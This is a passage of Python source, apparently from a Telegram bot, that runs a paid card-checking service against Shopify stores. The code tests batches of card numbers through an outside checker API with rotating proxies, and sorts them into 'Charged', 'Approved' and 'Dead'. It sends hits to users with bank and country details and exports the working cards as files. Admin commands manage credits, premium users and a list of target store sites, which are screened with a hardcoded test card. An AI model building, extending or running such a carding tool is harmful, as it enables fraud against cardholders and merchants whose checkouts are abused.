                            elif any(key in response_lower for key in ["declined", "generic_error", "generic", "decision_rule_block", "incorrect_number", "brand_not_supported", "payments_credit_card_base_expired"]):
                                all_results['dead'].append(res)
                            # ✅ الباقي يذهب إلى Dead (Declined)
                            else:
                                all_results['dead'].append(res)
                        queue.task_done()
                        now = time.time()
                        if now - last_update_time[0] >= PROGRESS_UPDATE_INTERVAL:
                            last_update_time[0] = now
                            if session_key in active_sessions:
                                try:
                                    await update_progress(user_id, status_msg.message_id, all_results, all_results['checked'])
                                except Exception as e:
                                    log_error(e, "update_progress")
                    except asyncio.CancelledError:
                        queue.task_done()
                        break
                    except Exception as e:
                        log_error(e, f"worker error for card {card}")
                        queue.task_done()
                        if 'errors' not in all_results:
                            all_results['errors'] = []
                        all_results['errors'].append({
                            'card': card,
                            'message': str(e),
                            'gateway': 'Unknown',
                            'price': '-',
                            'price_value': 0,
                            'api_used': 'None',
                            'proxy_used': 'None',
                            'attempts': []
                        })
        num_workers = min(MAX_CONCURRENT_CHECKS, len(cards))
        workers = []
        for _ in range(num_workers):
            task = asyncio.create_task(worker())
            workers.append(task)
        await asyncio.gather(*workers, return_exceptions=True)
        
        # ====== تحديث النتائج النهائية قبل الحذف ======
        if session_key in active_sessions:
            try:
                # تحديث آخر تقدم
                await update_progress(user_id, status_msg.message_id, all_results, all_results['checked'])
            except:
                pass
            
            # حفظ النتائج في المتغير العام
            SHOPIFY_SESSION_RESULTS[user_id] = all_results
            
            # حذف رسالة التقدم
            try:
                tele_bot.delete_message(user_id, status_msg.message_id)
            except:
                pass
            
            # إرسال النتائج النهائية
            try:
                await send_final_results(user_id, all_results)
            except Exception as e:
                log_error(e, "send_final_results")
                
            # تنظيف الجلسة
            del active_sessions[session_key]
            
    except asyncio.CancelledError:
        log_error(Exception("Task cancelled"), "start_mass_check cancelled")
        # حتى في حالة الإلغاء نرسل النتائج
        try:
            SHOPIFY_SESSION_RESULTS[user_id] = all_results
            tele_bot.delete_message(user_id, status_msg.message_id)
            await send_final_results(user_id, all_results)
        except:
            pass
    except Exception as e:
        log_error(e, "start_mass_check")
        try:
            tele_bot.send_message(user_id, premium_emoji(f"❌ An error occurred: {e}"))
        except:
            pass
    finally:
        # تنظيف إضافي
        active_sessions.pop(session_key, None)
        
        # تنظيف الملفات المؤقتة
        async def cleanup():
            await asyncio.sleep(300)
            SHOPIFY_SESSION_RESULTS.pop(user_id, None)
        asyncio.create_task(cleanup())

async def update_progress(user_id, message_id, results, current_attempt_count):
    elapsed = int(time.time() - results['start_time'])
    hours = elapsed // 3600
    minutes = (elapsed % 3600) // 60
    seconds = elapsed % 60
    total = results['total']
    checked = results['checked']
    remaining = total - checked
    percentage = int((checked / total) * 100) if total > 0 else 0
    bar_length = 16
    filled = int(bar_length * checked / total) if total > 0 else 0
    bar = "█" * filled + "░" * (bar_length - filled)
    credits = get_user_credits(user_id)
    last_api = results.get('last_api', 'Unknown')
    last_attempt = results.get('last_attempt', 0)
    last_proxy = results.get('last_proxy', 'None')
    
    progress_text = f"""💳 Card: <code>{results.get('last_card', 'None')[:16]}</code>
📝 {results.get('last_response', 'Waiting...')[:20]}
💰 {results.get('last_price', '-')[:7]}
🌐 API: <code>{last_api}</code>
🔌 Proxy: <code>{last_proxy[:30]}</code>
🔄 Attempt: <code>{last_attempt}</code>
∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼
{bar}
❌ Declined: {len(results.get('dead', []))}
⚠️ Errors: {len(results.get('errors', []))}
📊 {checked}/{total} ({percentage}%) | Remaining: {remaining}
⏱️ {hours:02d}:{minutes:02d}:{seconds:02d}
💰 Balance: {credits} credits
"""
    
    keyboard = types.InlineKeyboardMarkup(row_width=2)
    buttons = [
        types.InlineKeyboardButton(
            f" Charged {len(results['charged'])}",
            callback_data=f"shopify_export_charged:{user_id}",
            style="success",
            icon_custom_emoji_id="5343636681473935403"  # 💎
        ),
        types.InlineKeyboardButton(
            f" Approved {len(results['approved'])}",
            callback_data=f"shopify_export_approved:{user_id}",
            style="primary",
            icon_custom_emoji_id="6284909035321824602"  # ✅
        ),
        types.InlineKeyboardButton(
            f" Errors {len(results.get('errors', []))}",
            callback_data=f"shopify_export_errors:{user_id}",
            style="danger",
            icon_custom_emoji_id="4915853119839011973"  # ⚠️
        ),
        types.InlineKeyboardButton(
            " Stop",
            callback_data=f"stop_{user_id}",
            style="danger",
            icon_custom_emoji_id="6271674836628541366"  # 🛑
        )
    ]
    keyboard.add(buttons[0], buttons[1])
    keyboard.add(buttons[2], buttons[3])
    
    try:
        safe_edit(user_id, message_id, premium_emoji(progress_text), reply_markup=keyboard)
    except:
        pass

async def send_realtime_hit(user_id, result, hit_type):
    brand, bin_type, level, bank, country, flag = await get_bin_info(result['card'].split('|')[0])
    if hit_type == "Charged":
        status_text = "CHARGED"
    else:
        status_text = "APPROVED"
    message = f"""{status_text}

💳 CC <code>{result['card']}</code>

🛒 Gateway {result.get('gateway', 'Unknown')}
📝 Response {result['message'][:150]}
💰 Price {result.get('price', '-')}

🆔 BIN Info {brand} - {bin_type} - {level}
🏦 Bank {bank}
🥰 Country {country} {flag}"""
    try:
        tele_bot.send_message(user_id, premium_emoji(message))
    except:
        pass

async def send_final_results(user_id, results):
    elapsed = int(time.time() - results['start_time'])
    hits_text = ""
    if results['charged']:
        for r in results['charged'][:5]:
            hits_text += f" <code>{r['card']}</code>\n"
    if results['approved']:
        for r in results['approved'][:5]:
            hits_text += f" <code>{r['card']}</code>\n"
    if not hits_text:
        hits_text = "No hits found"
    errors_count = len(results.get('errors', []))
    credits = get_user_credits(user_id)
    
    summary = f"""✅ Check Complete! ✅

📊 Results:
   ├ ✅ Charged: {len(results['charged'])}
   ├ 🔥 Approved: {len(results['approved'])}
   ├ ❌ Declined: {len(results['dead'])}
   ├ ⚠️ Errors: {errors_count}
   └ 📊 Total: {results['total']}

Hits:
{hits_text}

💰 Your Balance: {credits} credits

💡 Made By @im_porto"""
    
    keyboard = types.InlineKeyboardMarkup(row_width=2)
    buttons = []
    
    if results['charged']:
        buttons.append(
            types.InlineKeyboardButton(
                f" Export Charged ({len(results['charged'])})",
                callback_data=f"shopify_export_charged:{user_id}",
                style="success",
                icon_custom_emoji_id="5343636681473935403"  # 💎
            )
        )
    
    if results['approved']:
        buttons.append(
            types.InlineKeyboardButton(
                f" Export Approved ({len(results['approved'])})",
                callback_data=f"shopify_export_approved:{user_id}",
                style="primary",
                icon_custom_emoji_id="6284909035321824602"  # ✅
            )
        )
    
    if results.get('errors'):
        buttons.append(
            types.InlineKeyboardButton(
                f" Export Errors ({errors_count})",
                callback_data=f"shopify_export_errors:{user_id}",
                style="danger",
                icon_custom_emoji_id="4915853119839011973"  # ⚠️
            )
        )
    
    # إضافة زر تنزيل النتائج الكاملة
    buttons.append(
        types.InlineKeyboardButton(
            " Download All",
            callback_data=f"shopify_export_all:{user_id}",
            icon_custom_emoji_id="5350747347724810871"  # 📥
        )
    )
    
    # ترتيب الأزرار
    if buttons:
        if len(buttons) == 1:
            keyboard.add(buttons[0])
        elif len(buttons) == 2:
            keyboard.add(buttons[0], buttons[1])
        elif len(buttons) == 3:
            keyboard.add(buttons[0], buttons[1])
            keyboard.add(buttons[2])
        else:
            keyboard.add(buttons[0], buttons[1])
            keyboard.add(buttons[2], buttons[3])
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"Venomx{timestamp}.txt"
    
    with open(filename, 'w', encoding='utf-8') as f:
        f.write("CC CHECKER RESULTS\n")
        f.write(f"CHARGED ({len(results['charged'])}):\n")
        for r in results['charged']:
            message = r['message'][:100].encode('utf-8', errors='ignore').decode('utf-8')
            f.write(f"{r['card']} | {r.get('gateway', 'Unknown')} | {r.get('price', '-')} | {message}\n")
        f.write("\n")
        f.write(f"APPROVED ({len(results['approved'])}):\n")
        for r in results['approved']:
            message = r['message'][:100].encode('utf-8', errors='ignore').decode('utf-8')
            f.write(f"{r['card']} | {r.get('gateway', 'Unknown')} | {r.get('price', '-')} | {message}\n")
        f.write("\n")
        f.write(f"DECLINED ({len(results['dead'])}):\n")
        for r in results['dead']:
            message = r['message'][:100].encode('utf-8', errors='ignore').decode('utf-8')
            f.write(f"{r['card']} | {r.get('gateway', 'Unknown')} | {r.get('price', '-')} | {message}\n")
        f.write("\n")
        f.write(f"ERRORS ({len(results.get('errors', []))}):\n")
        for r in results.get('errors', []):
            message = r['message'][:100].encode('utf-8', errors='ignore').decode('utf-8')
            f.write(f"{r['card']} | {r.get('gateway', 'Unknown')} | {r.get('price', '-')} | {message}\n")
    
    with open(filename, 'rb') as f:
        tele_bot.send_document(
            user_id, 
            f, 
            caption=premium_emoji(summary), 
            reply_markup=keyboard if buttons else None
        )
    
    try:
        os.remove(filename)
    except:
        pass

@tele_bot.callback_query_handler(func=lambda call: call.data.startswith('stop_'))
def stop_handler(call):
    user_id = int(call.data.split('_')[1])
    message_id = call.message.message_id
    session_key = f"{user_id}_{message_id}"
    if session_key in active_sessions:
        del active_sessions[session_key]
        safe_answer_callback(call, "🛑 Stopped", True)
        safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji("🛑 Checking stopped by user."))

@tele_bot.callback_query_handler(func=lambda call: call.data.startswith('shopify_export_charged:'))
def shopify_export_charged_callback(call):
    user_id = int(call.data.split(':')[1])
    if call.from_user.id != user_id:
        safe_answer_callback(call, "❌ Not your results!", True)
        return
    if user_id not in SHOPIFY_SESSION_RESULTS:
        safe_answer_callback(call, "❌ No results found!", True)
        return
    export_results(user_id, 'charged', 'CHARGED CARDS', call)

@tele_bot.callback_query_handler(func=lambda call: call.data.startswith('shopify_export_approved:'))
def shopify_export_approved_callback(call):
    user_id = int(call.data.split(':')[1])
    if call.from_user.id != user_id:
        safe_answer_callback(call, "❌ Not your results!", True)
        return
    if user_id not in SHOPIFY_SESSION_RESULTS:
        safe_answer_callback(call, "❌ No results found!", True)
        return
    export_results(user_id, 'approved', 'APPROVED CARDS', call)

@tele_bot.callback_query_handler(func=lambda call: call.data.startswith('shopify_export_errors:'))
def shopify_export_errors_callback(call):
    user_id = int(call.data.split(':')[1])
    if call.from_user.id != user_id:
        safe_answer_callback(call, "❌ Not your results!", True)
        return
    if user_id not in SHOPIFY_SESSION_RESULTS:
        safe_answer_callback(call, "❌ No results found!", True)
        return
    export_results(user_id, 'errors', 'ERROR CARDS', call)

@tele_bot.callback_query_handler(func=lambda call: call.data.startswith('shopify_export_all:'))
def shopify_export_all_callback(call):
    user_id = int(call.data.split(':')[1])
    if call.from_user.id != user_id:
        safe_answer_callback(call, "❌ Not your results!", True)
        return
    if user_id not in SHOPIFY_SESSION_RESULTS:
        safe_answer_callback(call, "❌ No results found!", True)
        return
    export_all_results(user_id, call)

def export_all_results(user_id, call):
    user_results = SHOPIFY_SESSION_RESULTS[user_id]
    total_cards = len(user_results.get('charged', [])) + len(user_results.get('approved', [])) + len(user_results.get('dead', [])) + len(user_results.get('errors', []))
    if total_cards == 0:
        safe_answer_callback(call, "❌ No cards found!", True)
        return
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"all_results_{timestamp}.txt"
    with open(filename, 'w', encoding='utf-8') as f:
        f.write("ALL RESULTS\n")
        f.write("=" * 40 + "\n\n")
        f.write(f"CHARGED ({len(user_results['charged'])}):\n")
        for r in user_results['charged']:
            message = r['message'][:100].encode('utf-8', errors='ignore').decode('utf-8')
            f.write(f"{r['card']} | {r.get('gateway', 'Unknown')} | {r.get('price', '-')} | {message}\n")
        f.write("\n")
        f.write(f"APPROVED ({len(user_results['approved'])}):\n")
        for r in user_results['approved']:
            message = r['message'][:100].encode('utf-8', errors='ignore').decode('utf-8')
            f.write(f"{r['card']} | {r.get('gateway', 'Unknown')} | {r.get('price', '-')} | {message}\n")
        f.write("\n")
        f.write(f"DECLINED ({len(user_results['dead'])}):\n")
        for r in user_results['dead']:
            message = r['message'][:100].encode('utf-8', errors='ignore').decode('utf-8')
            f.write(f"{r['card']} | {r.get('gateway', 'Unknown')} | {r.get('price', '-')} | {message}\n")
        f.write("\n")
        f.write(f"ERRORS ({len(user_results.get('errors', []))}):\n")
        for r in user_results.get('errors', []):
            message = r['message'][:100].encode('utf-8', errors='ignore').decode('utf-8')
            f.write(f"{r['card']} | {r.get('gateway', 'Unknown')} | {r.get('price', '-')} | {message}\n")
    safe_answer_callback(call, f"📤 Exporting {total_cards} cards...", False)
    with open(filename, 'rb') as f:
        tele_bot.send_document(user_id, f, caption=premium_emoji(f"📊 All Results\nTotal: {total_cards} cards"))
    try:
        os.remove(filename)
    except:
        pass

def export_results(user_id, export_type, title, call):
    user_results = SHOPIFY_SESSION_RESULTS[user_id]
    cards_list = user_results.get(export_type, [])
    if not cards_list:
        safe_answer_callback(call, f"❌ No {title.lower()} found!", True)
        return
    filename = f"{export_type}_cards.txt"
    content = f"{title}\n"
    content += "=" * 40 + "\n\n"
    for i, item in enumerate(cards_list, 1):
        message = item.get('message', 'N/A')[:100].encode('utf-8', errors='ignore').decode('utf-8')
        content += f"[{i}] Card: {item['card']}\n"
        content += f"    Response: {message}\n"
        content += f"    Gateway: {item.get('gateway', 'Unknown')}\n"
        content += f"    Price: {item.get('price', '-')}\n"
        content += "-" * 30 + "\n"
    content += f"\n📊 Total: {len(cards_list)} cards\n"
    with open(filename, 'w', encoding='utf-8') as f:
        f.write(content)
    safe_answer_callback(call, f"📤 Exporting {len(cards_list)} cards...", False)
    with open(filename, 'rb') as f:
        tele_bot.send_document(user_id, f, caption=premium_emoji(f"<b>{title}</b>\n Total: {len(cards_list)} cards"))
    try:
        os.remove(filename)
    except:
        pass

@tele_bot.message_handler(commands=['addcredits'])
@safe_handler
def add_credits_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied. Admin only."))
        return
    try:
        parts = message.text.split()
        if len(parts) != 3:
            tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/addcredits user_id amount</code>\n\nExample:\n<code>/addcredits 5621614605 1000</code>"))
            return
        target_id = int(parts[1])
        amount = int(parts[2])
        if amount <= 0:
            tele_bot.reply_to(message, premium_emoji("❌ Amount must be greater than 0!"))
            return
        new_balance = add_user_credits(target_id, amount)
        with CREDIT_CACHE_LOCK:
            CREDIT_CACHE.pop(str(target_id), None)
            LAST_CACHE_UPDATE.pop(str(target_id), None)
        tele_bot.reply_to(message, premium_emoji(f"✅ Added <code>{amount}</code> credits to user <code>{target_id}</code>!\n\n💰 New balance: <code>{new_balance}</code> credits"))
        try:
            tele_bot.send_message(target_id, premium_emoji(f"🎉 <b>Credits Added!</b>\n\nYou received <code>{amount}</code> credits.\n💰 New balance: <code>{new_balance}</code> credits"))
        except:
            pass
    except ValueError:
        tele_bot.reply_to(message, premium_emoji("❌ Invalid user ID or amount!"))
    except Exception as e:
        tele_bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['setcredits'])
@safe_handler
def set_credits_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied. Admin only."))
        return
    try:
        parts = message.text.split()
        if len(parts) != 3:
            tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/setcredits user_id amount</code>\n\nExample:\n<code>/setcredits 5621614605 5000</code>"))
            return
        target_id = int(parts[1])
        amount = int(parts[2])
        if amount < 0:
            tele_bot.reply_to(message, premium_emoji("❌ Amount cannot be negative!"))
            return
        set_user_credits(target_id, amount)
        with CREDIT_CACHE_LOCK:
            CREDIT_CACHE.pop(str(target_id), None)
            LAST_CACHE_UPDATE.pop(str(target_id), None)
        tele_bot.reply_to(message, premium_emoji(f"✅ Set balance for user <code>{target_id}</code> to <code>{amount}</code> credits!"))
        try:
            tele_bot.send_message(target_id, premium_emoji(f"🔄 <b>Balance Updated!</b>\n\n💰 New balance: <code>{amount}</code> credits"))
        except:
            pass
    except ValueError:
        tele_bot.reply_to(message, premium_emoji("❌ Invalid user ID or amount!"))
    except Exception as e:
        tele_bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['allcredits'])
@safe_handler
def all_credits_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied. Admin only."))
        return
    credits_data = load_credits()
    if not credits_data:
        tele_bot.reply_to(message, premium_emoji("📭 No users found."))
        return
    sorted_users = sorted(credits_data.items(), key=lambda x: x[1], reverse=True)
    text = "💰 <b>All Users Credits</b>\n\n"
    for i, (uid, balance) in enumerate(sorted_users[:50], 1):
        text += f"{i}. <code>{uid}</code> → {balance} credits\n"
    if len(sorted_users) > 50:
        text += f"\n... and {len(sorted_users) - 50} more users"
    text += f"\n\n📊 Total Users: {len(sorted_users)}"
    if len(text) > 4000:
        filename = f"all_credits_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        with open(filename, 'w', encoding='utf-8') as f:
            f.write("ALL USERS CREDITS\n")
            f.write("=" * 40 + "\n\n")
            for uid, balance in sorted_users:
                f.write(f"{uid} | {balance} credits\n")
        with open(filename, 'rb') as f:
            tele_bot.send_document(message.chat.id, f, caption=premium_emoji(f"📊 All Users Credits\nTotal Users: {len(sorted_users)}"))
        try:
            os.remove(filename)
        except:
            pass
    else:
        tele_bot.reply_to(message, premium_emoji(text))

@tele_bot.message_handler(commands=['addpremium'])
@safe_handler
def add_premium_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    try:
        parts = message.text.split()
        if len(parts) != 2:
            tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/addpremium user_id</code>"))
            return
        target_id = int(parts[1])
        result = add_premium_user_sync(target_id)
        if result:
            tele_bot.reply_to(message, premium_emoji(f"✅ User <code>{target_id}</code> added to premium!"))
            try:
                tele_bot.send_message(target_id, premium_emoji("🎉 Congratulations! You have been granted premium access to the bot!"))
            except:
                pass
        else:
            tele_bot.reply_to(message, premium_emoji(f"⚠️ User <code>{target_id}</code> is already premium."))
    except ValueError:
        tele_bot.reply_to(message, premium_emoji("❌ Invalid user ID."))
    except Exception as e:
        tele_bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['removepremium'])
@safe_handler
def remove_premium_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    try:
        parts = message.text.split()
        if len(parts) != 2:
            tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/removepremium user_id</code>"))
            return
        target_id = int(parts[1])
        if target_id in ADMIN_ID:
            tele_bot.reply_to(message, premium_emoji("⚠️ Cannot remove admin from premium."))
            return
        result = remove_premium_user_sync(target_id)
        if result:
            tele_bot.reply_to(message, premium_emoji(f"✅ User <code>{target_id}</code> removed from premium."))
            try:
                tele_bot.send_message(target_id, premium_emoji("⚠️ Your premium access has been removed."))
            except:
                pass
        else:
            tele_bot.reply_to(message, premium_emoji(f"⚠️ User <code>{target_id}</code> is not premium."))
    except ValueError:
        tele_bot.reply_to(message, premium_emoji("❌ Invalid user ID."))
    except Exception as e:
        tele_bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['listpremium'])
@safe_handler
def list_premium_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    premium_users = load_premium_users()
    if not premium_users:
        tele_bot.reply_to(message, premium_emoji("📭 No premium users found."))
        return
    premium_list = "\n".join([f"• <code>{uid}</code>" for uid in premium_users])
    tele_bot.reply_to(message, premium_emoji(f"🔑 <b>Premium Users ({len(premium_users)})</b>\n\n{premium_list}"))

@tele_bot.message_handler(commands=['stats'])
@safe_handler
def stats_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    premium_users = load_premium_users()
    sites = load_sites()
    proxies = load_proxies()
    credits_data = load_credits()
    api_stats = api_manager.get_stats()
    api_text = ""
    for api, stats in api_stats.items():
        api_text += f"├ {stats['alive']} <code>{api}</code> | {stats['avg_time']}\n"
    stats_text = f"""📊 <b>Bot Statistics</b>

🔑 <b>Admins:</b> {len(ADMIN_ID)}
💎 <b>Premium Users:</b> {len(premium_users)}
💰 <b>Total Users:</b> {len(credits_data)}
🌐 <b>Sites:</b> {len(sites)}
🔌 <b>Proxies:</b> {len(proxies)}

📡 <b>APIs Status:</b>
{api_text}
📊 <b>Credit Stats:</b>
├ 💰 Cost per check: {CHARGE_COST}
└ 💎 Charged hit cost: {HIT_CHARGE_COST}

🤖 <b>Bot Status:</b> Running ✅"""
    tele_bot.reply_to(message, premium_emoji(stats_text))

@tele_bot.message_handler(commands=['addsites'])
@safe_handler
def add_sites_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    if not message.reply_to_message or not message.reply_to_message.document:
        tele_bot.reply_to(message, premium_emoji("📝 Please reply to a .txt file with the command:\n<code>/addsites</code>"))
        return
    if not message.reply_to_message.document.file_name.endswith('.txt'):
        tele_bot.reply_to(message, premium_emoji("❌ Please reply to a .txt file."))
        return
    status_msg = tele_bot.reply_to(message, premium_emoji("🔄 Processing sites file..."))
    run_async(add_sites_async(message, status_msg))

async def add_sites_async(message, status_msg):
    try:
        file_info = tele_bot.get_file(message.reply_to_message.document.file_id)
        file_path = f"temp_sites_{int(time.time())}.txt"
        downloaded_file = tele_bot.download_file(file_info.file_path)
        with open(file_path, "wb") as f:
            f.write(downloaded_file)
        sites = []
        with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith('#'):
                    if not line.startswith('http'):
                        line = f'https://{line}'
                    sites.append(line)
        os.remove(file_path)
        if not sites:
            safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji("❌ No valid sites found in file."))
            return
        safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(f"🔄 Checking {len(sites)} sites..."))
        proxies = load_proxies()
        if not proxies:
            current_sites = load_sites()
            all_sites = current_sites + sites
            all_sites = list(dict.fromkeys(all_sites))
            with open(SITES_FILE, "w", encoding='utf-8') as f:
                for site in all_sites:
                    f.write(f"{site}\n")
            safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(f"✅ Added {len(sites)} sites without checking!\n📊 Total sites: {len(all_sites)}"))
            return
        alive_sites = []
        dead_sites = []
        sites_with_price = []
        batch_size = 10
        total = len(sites)
        for i in range(0, total, batch_size):
            batch = sites[i:i + batch_size]
            tasks = [test_site_with_price(site, random.choice(proxies)) for site in batch]
            results = await asyncio.gather(*tasks)
            for res in results:
                if res["status"] == "alive":
                    alive_sites.append(res["site"])
                    sites_with_price.append({"url": res["site"], "price": res.get("price", 0.0)})
                else:
                    dead_sites.append(res["site"])
            safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(f"🔄 Checking sites...\n\nChecked: {len(alive_sites) + len(dead_sites)}/{total}\n✅ Alive: {len(alive_sites)}\n❌ Dead: {len(dead_sites)}"))
        current_sites = load_sites()
        all_sites = current_sites + alive_sites
        all_sites = list(dict.fromkeys(all_sites))
        with open(SITES_FILE, "w", encoding='utf-8') as f:
            for site in all_sites:
                f.write(f"{site}\n")
        await save_sites_with_price(sites_with_price)
        result_text = f"""✅ <b>Sites updated successfully!</b>

📊 Total sites received: {total}
✅ Alive (added): {len(alive_sites)}
❌ Dead (ignored): {len(dead_sites)}
📁 Total sites in file: {len(all_sites)}

🌐 <b>Added sites:</b>
{chr(10).join([f"• {s}" for s in alive_sites[:5]])}{'...' if len(alive_sites) > 5 else ''}"""
        safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(result_text))
    except Exception as e:
        log_error(e, "add_sites_async")
        safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['site'])
@safe_handler
def site_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    sites = load_sites()
    if not sites:
        tele_bot.reply_to(message, premium_emoji("❌ sites.txt is empty."))
        return
    proxies = load_proxies()
    if not proxies:
        tele_bot.reply_to(message, premium_emoji("❌ No proxies available!\n\n⚠️ Please contact admin to add proxies."))
        return
    status_msg = tele_bot.reply_to(message, premium_emoji(f"🔄 Checking {len(sites)} sites..."))
    run_async(site_check_async(sites, proxies, status_msg))

async def site_check_async(sites, proxies, status_msg):
    alive_sites = []
    dead_sites = []
    sites_with_price = []
    batch_size = 10
    total = len(sites)
    for i in range(0, total, batch_size):
        batch = sites[i:i + batch_size]
        fresh_proxies = load_proxies()
        if not fresh_proxies:
            fresh_proxies = proxies
        tasks = [test_site_with_price(site, random.choice(fresh_proxies)) for site in batch]
        results = await asyncio.gather(*tasks)
        for res in results:
            if res['status'] == 'alive':
                alive_sites.append(res['site'])
                sites_with_price.append({'url': res['site'], 'price': res.get('price', 0.0)})
            else:
                dead_sites.append(res['site'])
        safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(f"🔄 Checking sites...\n\nChecked: {len(alive_sites) + len(dead_sites)}/{total}\nAlive: {len(alive_sites)}\nDead: {len(dead_sites)}"))
    with open(SITES_FILE, 'w', encoding='utf-8') as f:
        for site in alive_sites:
            f.write(f"{site}\n")
    await save_sites_with_price(sites_with_price)
    safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(f"✅ Site check complete!\n\nTotal: {total}\nAlive: {len(alive_sites)}\nRemoved: {len(dead_sites)}"))

async def test_site_with_price(site, proxy):
    test_card = "4031630422575208|01|2030|280"
    try:
        if not site.startswith('http'):
            site = f'https://{site}'
        proxy_str = None
        if proxy:
            proxy = proxy.strip()
            proxy_parts = proxy.split(':')
            if len(proxy_parts) == 4:
                ip, port, user, password = proxy_parts
                safe_user = urllib.parse.quote_plus(user)
                safe_password = urllib.parse.quote_plus(password)
                proxy_str = f"http://{safe_user}:{safe_password}@{ip}:{port}"
            elif len(proxy_parts) == 2:
                ip, port = proxy_parts
                proxy_str = f"http://{ip}:{port}"
            else:
                if not proxy.startswith('http://') and not proxy.startswith('https://'):
                    proxy_str = f"http://{proxy}"
                else:
                    proxy_str = proxy
        api_url = api_manager.get_best_api()
        if 'autosh.up.railway.app' in api_url:
            url = f'{api_url}?site={site}&cc={test_card}'
        else:
            url = f'{api_url}?cc={test_card}&site={site}'
        if proxy_str:
            safe_proxy_param = urllib.parse.quote_plus(proxy_str)
            url += f'&proxy={safe_proxy_param}'
        sess = await get_session()
        async with sess.get(url) as resp:
            if resp.status != 200:
                return {'site': site, 'status': 'dead', 'price': 0.0}
            try:
                raw = await resp.json()
            except:
                return {'site': site, 'status': 'dead', 'price': 0.0}
        response_msg = raw.get('Response', '')
        gateway = ': Venom Shopify'
        price_display = raw.get('Price', '-')
        price_value = get_price_from_response(raw)
        status = raw.get('Status', '')
        if status and status.upper() in ['DECLINED', 'CARD_DECLINED', 'ERROR']:
            return {'site': site, 'status': 'alive', 'price': price_value}
        if is_site_dead(response_msg, gateway, price_display):
            return {'site': site, 'status': 'dead', 'price': 0.0}
        else:
            return {'site': site, 'status': 'alive', 'price': price_value}
    except Exception as e:
        if 'log_error' in globals():
            log_error(e, f"Error in test_site_with_price for site: {site}")
        return {'site': site, 'status': 'dead', 'price': 0.0}

@tele_bot.message_handler(commands=['rm'])
@safe_handler
def remove_site_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    try:
        url_to_remove = message.text.split(' ', 1)[1].strip()
        if not url_to_remove:
            tele_bot.reply_to(message, premium_emoji("❌ Usage: <code>/rm https://site.com</code>"))
            return
        current_sites = load_sites()
        if url_to_remove not in current_sites:
            tele_bot.reply_to(message, premium_emoji(f"❌ Site not found: <code>{url_to_remove}</code>"))
            return
        new_sites = [site for site in current_sites if site != url_to_remove]
        with open(SITES_FILE, 'w', encoding='utf-8') as f:
            for site in new_sites:
                f.write(f"{site}\n")
        tele_bot.reply_to(message, premium_emoji(f"✅ Site removed!\n\n<code>{url_to_remove}</code>"))
    except:
        tele_bot.reply_to(message, premium_emoji("❌ Usage: <code>/rm https://site.com</code>"))

@tele_bot.message_handler(commands=['getsites'])
@safe_handler
def get_sites_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    sites = load_sites()
    if not sites:
        tele_bot.reply_to(message, premium_emoji("❌ No sites in sites.txt"))
        return
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"sites_{timestamp}.txt"
    with open(filename, 'w', encoding='utf-8') as f:
        for site in sites:
            f.write(f"{site}\n")
    with open(filename, 'rb') as f:
        tele_bot.send_document(message.chat.id, f, caption=premium_emoji(f"📋 All Sites ({len(sites)})"))
    try:
        os.remove(filename)
    except:
        pass

@tele_bot.message_handler(commands=['clearsites'])
@safe_handler
def clear_sites_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    sites = load_sites()
    if not sites:
        tele_bot.reply_to(message, premium_emoji("❌ sites.txt is already empty."))
        return
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    backup_filename = f"sites_backup_{timestamp}.txt"
    with open(backup_filename, 'w', encoding='utf-8') as f:
        for site in sites:
            f.write(f"{site}\n")
    with open(backup_filename, 'rb') as f:
        tele_bot.send_document(message.chat.id, f, caption=premium_emoji(f"📦 Backup of {len(sites)} sites"))
    try:
        os.remove(backup_filename)
    except:
        pass
    with open(SITES_FILE, 'w', encoding='utf-8') as f:
        f.write("")
    tele_bot.reply_to(message, premium_emoji(f"✅ Cleared all {len(sites)} sites!"))

@tele_bot.message_handler(commands=['addsite'])
@safe_handler
def add_single_site(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied. Admin only."))
